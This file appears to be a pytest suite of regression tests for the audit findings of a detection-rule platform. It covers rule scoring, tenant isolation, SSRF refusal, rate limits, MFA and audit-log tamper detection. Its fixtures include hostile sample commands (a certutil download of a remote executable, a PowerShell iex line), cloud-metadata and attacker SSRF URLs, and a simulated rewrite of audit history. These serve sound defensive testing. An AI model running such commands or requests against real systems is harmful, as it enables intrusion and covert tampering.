"""Regression tests for the v1.2 audit findings (one block per finding)."""
import concurrent.futures as cf
import http.server
import json
import os
import socket
import sqlite3
import stat
import threading

import pytest
from conftest import login

from blindspot import config, db, fixer, judge, labs, llm, security, seed, services

NEVER = """title: Never Matches
id: 3f1c2d6e-8a5b-4c7d-9e0f-1a2b3c4d5e6f
status: test
description: A rule that cannot match anything, used to test the judge honesty.
author: audit
logsource: {product: windows, category: process_creation}
detection:
  selection:
    CommandLine|contains: 'zzzz-this-string-never-appears'
  condition: selection
falsepositives: [none]
tags: [attack.execution, attack.t1059.001]
level: high
"""


# ---------------------------------------------------------------- 1. Judge: no evidence, no score
def test_judge_never_matching_rule_is_unverified(data_dir):
    r = judge.judge(None, NEVER, use_llm=False)
    assert r["verdict"] == "unverified" and r["overall"] <= 49
    assert r["agents"]["detection"]["metrics"]["state"] == "no_match"
    assert r["evidence"]["detected_any"] is False


def test_judge_separates_telemetry_mismatch(data_dir):
    dns = NEVER.replace("category: process_creation", "category: dns_query").replace("CommandLine", "QueryName")
    r = judge.judge(None, dns, use_llm=False)
    assert r["agents"]["detection"]["metrics"]["state"] == "no_telemetry"
    assert r["verdict"] == "unverified" and r["overall"] <= 49


def test_judge_failing_on_labs_is_weak(client):
    eng = login(client, "engineer")
    ev = {"EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational", "Image": "C:\\x\\powershell.exe",
          "CommandLine": "powershell -nop -c iex(something)"}
    labs.create_lab(seed.DEMO_TENANT, "ps lab", 1, "train", ["T1059.001"], [ev], [], "user:engineer")
    r = judge.judge(seed.DEMO_TENANT, NEVER, use_llm=False)
    assert r["verdict"] == "weak" and "labs" in r["summary"]["failing_agents"]


def test_good_rules_still_score(data_dir):
    r = judge.judge(None, seed.RULES[0], use_llm=False)
    assert r["verdict"] == "weak" and 60 < r["overall"] < 85   # measured, not capped
    p = fixer.propose(None, seed.RULES[0], use_llm=False)
    assert p["after"]["verdict"] == "strong"


# ---------------------------------------------------------------- 2. AutoFix tenant isolation
def test_autofix_has_no_global_tenant_state():
    import inspect
    src = inspect.getsource(fixer)
    assert "_TENANT" not in src and "global " not in src


def test_autofix_concurrent_tenants_do_not_mix(seeded):
    T1 = seed.DEMO_TENANT
    security.create_tenant("other-co", "Other", "bank")
    for y in seed.RULES:
        services.add_rule("other-co", y, "user:x")
    lab_ev = {"EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational", "Image": "C:\\Windows\\System32\\certutil.exe",
              "CommandLine": "certutil.exe -split -f -URL http://10.9.9.9/x.exe x.exe"}
    labs.create_lab(T1, "certutil -URL", 1, "train", ["T1105"], [lab_ev], [], "user:engineer")
    certutil = next(y for y in seed.RULES if "Certutil Download" in y)
    seq_a = fixer.propose(T1, certutil, use_llm=False)["proposed_yaml"]
    seq_b = fixer.propose("other-co", certutil, use_llm=False)["proposed_yaml"]
    assert seq_a != seq_b  # tenant A learned from its lab, tenant B did not
    with cf.ThreadPoolExecutor(6) as ex:
        futs = [(t, ex.submit(fixer.propose, t, certutil, False)) for t in [T1, "other-co"] * 4]
        for t, f in futs:
            assert f.result()["proposed_yaml"] == (seq_a if t == T1 else seq_b)


# ---------------------------------------------------------------- 3. SSRF
@pytest.mark.parametrize("prov,url", [
    ("openai", "http://169.254.169.254/latest"), ("openai", "https://169.254.169.254"), ("openai", "https://127.0.0.1:8443"),
    ("openai", "https://evil.example.com/v1"), ("openai", "https://user:pw@api.openai.com/v1"),
    ("deepseek", "https://api.openai.com"), ("anthropic", "https://metadata.google.internal"), ("ollama", ""),
])
def test_ssrf_destinations_refused(data_dir, prov, url):
    security.create_tenant("t-ssrf", "x")
    with pytest.raises(ValueError):
        llm.set_config("t-ssrf", prov, base_url=url, api_key="sk-secret")


def test_ssrf_allowed_provider_and_dns_rebinding(data_dir, monkeypatch):
    security.create_tenant("t-ssrf", "x")
    llm.set_config("t-ssrf", "deepseek", base_url="https://api.deepseek.com", api_key="sk-x")
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: [(2, 1, 6, "", ("10.0.0.5", 443))])
    with pytest.raises(llm.UnsafeDestination):        # allowlisted name now resolving inside the network
        llm.check_destination("deepseek", "https://api.deepseek.com")
    with pytest.raises(llm.LLMUnavailable):           # and the call path refuses it too
        llm.complete("t-ssrf", "s", "p")


def test_pinned_request_keeps_host_header(data_dir):
    config.LLM_ALLOW_PRIVATE = True
    seen = {}

    class H(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            seen["host"] = self.headers.get("Host")
            self.rfile.read(int(self.headers["Content-Length"]))
            out = json.dumps({"choices": [{"message": {"content": "ok"}}]}).encode()
            self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers(); self.wfile.write(out)

        def log_message(self, *a):
            pass
    srv = http.server.HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    security.create_tenant("t-pin", "x")
    llm.set_config("t-pin", "openai", base_url=f"http://localhost:{srv.server_port}", api_key="k")
    assert llm.complete("t-pin", "s", "p") == "ok"
    assert seen["host"] == f"localhost:{srv.server_port}"   # connected to the pinned IP, Host preserved
    srv.shutdown()


# ---------------------------------------------------------------- 4. resource limits
def test_body_limit_and_event_caps(client):
    eng = login(client, "engineer")
    config.MAX_BODY_BYTES = 10_000
    r = client.post("/api/ingest/raw", content="x" * 20_000, headers={**eng, "Content-Type": "text/plain"})
    assert r.status_code == 413
    config.MAX_BODY_BYTES = 50 * 1024 * 1024
    config.MAX_EVENTS_PER_BATCH = 5
    r = client.post("/api/ingest", json={"events": [{"a": i} for i in range(6)]}, headers=eng)
    assert r.status_code == 400 and "at most 5" in r.json()["error"]
    config.MAX_EVENTS_PER_BATCH = 20000


def test_login_and_heavy_rate_limits(client):
    config.LOGIN_RATE_PER_MIN = 3
    codes = [client.post("/api/auth/login", json={"tenant": "telecom-demo", "username": "nobody", "password": "x" * 10}).status_code
             for _ in range(5)]
    assert codes[:3] == [401, 401, 401] and codes[3] == 429
    config.LOGIN_RATE_PER_MIN = 10_000
    eng = login(client, "engineer")
    config.HEAVY_RATE_PER_MIN = 2
    rid = client.get("/api/rules", headers=eng).json()[0]["id"]
    codes = [client.post(f"/api/rules/{rid}/judge", headers=eng).status_code for _ in range(3)]
    assert codes == [200, 200, 429]
    config.HEAVY_RATE_PER_MIN = 10_000


# ---------------------------------------------------------------- 5. evaluation methodology
def test_strict_regression_classification():
    from sigma_realworld import classify
    assert classify(10, 1) == "under" and classify(1, 2) == "over" and classify(3, 3) == "exact"
    assert classify(None, 0) == "no_expected_count_missed"


def test_evtx_xml_flattening():
    from blindspot import events
    xml = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Sysmon"/>'
           '<EventID>1</EventID><Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>pc1</Computer></System>'
           '<EventData><Data Name="Image">C:\\a.exe</Data><Data Name="CommandLine">a -b</Data></EventData></Event>')
    e = events.from_evtx_xml(xml)
    assert e["EventID"] == 1 and e["Image"] == "C:\\a.exe" and e["Provider_Name"] == "Microsoft-Windows-Sysmon"


# ---------------------------------------------------------------- 6. startup
def test_wait_ready_gives_up_on_dead_engine():
    from blindspot import engine
    old = config.ENGINE_URL
    config.ENGINE_URL = "http://127.0.0.1:1"
    try:
        assert engine.wait_ready(0.5) is False
    finally:
        config.ENGINE_URL = old


# ---------------------------------------------------------------- 8. labs, auth, audit, budget
def test_lab_multi_technique_events(seeded):
    ev = {"EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational", "Image": "C:\\x\\powershell.exe",
          "CommandLine": "powershell -enc AAAA certutil"}
    labs.create_lab(seed.DEMO_TENANT, "multi", 1, "train", ["T1105", "T1059.001"], [ev], [], "user:engineer")
    corpus = labs.training_corpus(seed.DEMO_TENANT)
    assert corpus["mal"][0][2] == ["T1059.001", "T1105"]
    ps = next(r for r in services.list_rules(seed.DEMO_TENANT) if r["title"] == "Encoded PowerShell Command")
    rep = services.judge_rule(seed.DEMO_TENANT, ps["id"], "user:x", use_llm=False)
    assert rep["agents"]["labs"]["metrics"]["lab_events"] == 1       # not lost to "first technique only"
    labs.create_lab(seed.DEMO_TENANT, "override", 1, "train", ["T1105"], [{**ev, "_technique": "T1059.001"}], [], "user:engineer")
    assert labs.training_corpus(seed.DEMO_TENANT)["mal"][1][2] == ["T1059.001"]


def test_no_builtin_demo_password(data_dir, monkeypatch):
    import importlib
    monkeypatch.delenv("BLINDSPOT_DEMO_PASSWORD", raising=False)
    mod = importlib.reload(seed)
    try:
        assert mod.DEMO_PASSWORD != "Blindspot!2026" and len(mod.DEMO_PASSWORD) >= 16
        mod.seed(judge=False)
        cred = data_dir / "DEMO_CREDENTIALS.txt"
        assert stat.S_IMODE(os.stat(cred).st_mode) == 0o600 and mod.DEMO_PASSWORD in cred.read_text()
    finally:
        monkeypatch.setenv("BLINDSPOT_DEMO_PASSWORD", "Blindspot!2026")
        importlib.reload(seed)


def test_mfa_reenrollment_needs_password_and_code(client):
    h = login(client, "analyst")
    assert client.post("/api/auth/totp/enroll", json={"password": "wrong-password!"}, headers=h).status_code == 401
    enr = client.post("/api/auth/totp/enroll", json={"password": "Blindspot!2026"}, headers=h).json()
    client.post("/api/auth/totp/verify", json={"code": security.totp_code(enr["secret"])}, headers=h)
    # stolen session + known password but no current code → refused
    assert client.post("/api/auth/totp/enroll", json={"password": "Blindspot!2026"}, headers=h).status_code == 401
    ok = client.post("/api/auth/totp/enroll", json={"password": "Blindspot!2026", "code": security.totp_code(enr["secret"])}, headers=h)
    assert ok.status_code == 200


def test_audit_chain_cannot_be_rebuilt_without_key(client, data_dir):
    import hashlib
    aud = login(client, "auditor")
    assert client.get("/api/audit/verify", headers=aud).json()["ok"] is True
    con = sqlite3.connect(data_dir / "tenants" / "telecom-demo.db")
    rows = con.execute("SELECT seq,ts,actor,action,target,detail FROM audit ORDER BY seq").fetchall()
    prev = "0" * 64
    for seq, ts, actor, action, target, detail in rows:     # attacker rewrites history and re-chains with SHA-256
        actor = "user:intruder" if seq == 3 else actor
        h = hashlib.sha256("|".join([prev, repr(ts), actor, action, target or "", detail]).encode()).hexdigest()
        con.execute("UPDATE audit SET actor=?, prev_hash=?, hash=? WHERE seq=?", (actor, prev, h, seq))
        prev = h
    con.commit(); con.close()
    v = client.get("/api/audit/verify", headers=aud).json()
    assert v["ok"] is False


def test_audit_truncation_detected_by_anchor(client, data_dir):
    aud = login(client, "auditor")
    assert client.get("/api/audit/verify", headers=aud).json()["ok"] is True   # anchors the head
    con = sqlite3.connect(data_dir / "tenants" / "telecom-demo.db")
    last = con.execute("SELECT MAX(seq) FROM audit").fetchone()[0]
    con.execute("DELETE FROM audit WHERE seq >= ?", (last - 2,))
    con.commit(); con.close()
    assert client.get("/api/audit/verify", headers=aud).json()["ok"] is False


def test_llm_budget_is_atomic_under_concurrency(data_dir):
    config.LLM_ALLOW_PRIVATE = True

    class H(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            self.rfile.read(int(self.headers["Content-Length"]))
            out = json.dumps({"choices": [{"message": {"content": "x"}}]}).encode()
            self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers(); self.wfile.write(out)

        def log_message(self, *a):
            pass
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    security.create_tenant("t-budget", "x", budget=0.075)     # LLM cap = 40% = $0.03
    llm.set_config("t-budget", "openai", base_url=f"http://127.0.0.1:{srv.server_port}", api_key="k")

    def call(_):
        try:
            llm.complete("t-budget", "s" * 200, "p" * 800, max_tokens=1200)
            return 1
        except llm.LLMUnavailable:
            return 0
    with cf.ThreadPoolExecutor(12) as ex:
        ok = sum(ex.map(call, range(24)))
    st = llm.budget_status("t-budget")
    srv.shutdown()
    assert st["llm_spent_usd"] <= st["llm_cap_usd"] + 1e-9
    assert 0 < ok < 24
